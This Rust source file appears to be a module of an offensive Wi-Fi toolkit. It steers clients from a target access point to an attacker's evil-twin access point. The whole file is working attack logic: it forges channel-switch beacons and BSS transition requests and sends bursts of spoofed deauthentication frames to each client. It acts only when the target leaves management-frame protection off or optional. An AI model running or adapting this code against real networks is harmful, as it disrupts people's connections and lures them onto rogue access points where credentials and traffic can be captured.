//! Portal steering ladder.

use std::collections::BTreeMap;
use std::time::{Duration, Instant};

use wifit3_protocol::btm::build_btm_request;
use wifit3_protocol::csa::build_csa_beacon;
use wifit3_protocol::deauth::build_deauth;
use wifit3_types::dot11::PmfPosture;
use wifit3_wireless::radio::RadioInterface;

const STEER_PERIOD: Duration = Duration::from_secs(3);
const BURST: usize = 6;
const GAP: Duration = Duration::from_millis(2);
const DEAUTH_REASON: u8 = 7;
const DEAUTH_BURST: usize = 3;
const MAX_DEAUTH_KICKS: usize = 3;

pub struct PortalSteering {
    target_bssid: [u8; 6],
    twin_bssid: [u8; 6],
    twin_channel: u8,
    pub target_channel: u8,
    csa: Option<Vec<u8>>,
    steerable: bool,
    btm_ok: bool,
    last_pass: Option<Instant>,
    pub passes: usize,
    pub csa_sent: usize,
    pub btm_sent: usize,
    pub deauth_sent: usize,
    deauth_kicks: BTreeMap<[u8; 6], usize>,
}

impl PortalSteering {
    pub fn new(
        target_bssid: [u8; 6],
        twin_bssid: [u8; 6],
        twin_channel: u8,
        target_channel: u8,
        real_beacon: Option<&[u8]>,
        pmf_posture: PmfPosture,
    ) -> Self {
        let steerable = pmf_posture == PmfPosture::Disabled || pmf_posture == PmfPosture::Optional;
        let btm_ok = twin_bssid != target_bssid;
        let mut csa = None;
        if let Some(rb) = real_beacon {
            if twin_channel != target_channel {
                csa = build_csa_beacon(rb, i32::from(twin_channel), i32::from(target_channel), 3)
                    .ok();
            }
        }
        Self {
            target_bssid,
            twin_bssid,
            twin_channel,
            target_channel,
            csa,
            steerable,
            btm_ok,
            last_pass: None,
            passes: 0,
            csa_sent: 0,
            btm_sent: 0,
            deauth_sent: 0,
            deauth_kicks: BTreeMap::new(),
        }
    }

    pub fn active(&self) -> bool {
        self.btm_ok || self.csa.is_some() || self.steerable
    }

    pub fn due(&self, now: Instant) -> bool {
        match self.last_pass {
            None => true,
            Some(t) => now.duration_since(t) >= STEER_PERIOD,
        }
    }

    pub fn punt(&mut self, iface: &mut dyn RadioInterface, clients: &[[u8; 6]]) {
        self.passes += 1;
        self.last_pass = Some(Instant::now());
        if let Some(csa) = &self.csa {
            for _ in 0..BURST {
                let _ = iface.send_no_wait(csa);
                self.csa_sent += 1;
                std::thread::sleep(GAP);
            }
        }
        if self.btm_ok && self.steerable {
            for mac in clients {
                for _ in 0..BURST {
                    let frame = build_btm_request(
                        mac,
                        &self.target_bssid,
                        &self.target_bssid,
                        &self.twin_bssid,
                        i32::from(self.twin_channel),
                        None,
                        1,
                        false,
                        false,
                        0,
                        0,
                        100,
                        7,
                        [0, 0],
                    )
                    .unwrap_or_else(|_| Vec::new());
                    let _ = iface.send_no_wait(&frame);
                    self.btm_sent += 1;
                }
            }
        }
        if self.steerable {
            for mac in clients {
                let kicks = self.deauth_kicks.get(mac).copied().unwrap_or(0);
                if kicks >= MAX_DEAUTH_KICKS {
                    continue;
                }
                self.deauth_kicks.insert(*mac, kicks + 1);
                let frame = build_deauth(
                    mac,
                    &self.target_bssid,
                    &self.target_bssid,
                    DEAUTH_REASON as u16,
                    false,
                    [0, 0],
                );
                for _ in 0..DEAUTH_BURST {
                    let _ = iface.send_no_wait(&frame);
                    self.deauth_sent += 1;
                }
            }
        }
    }
}
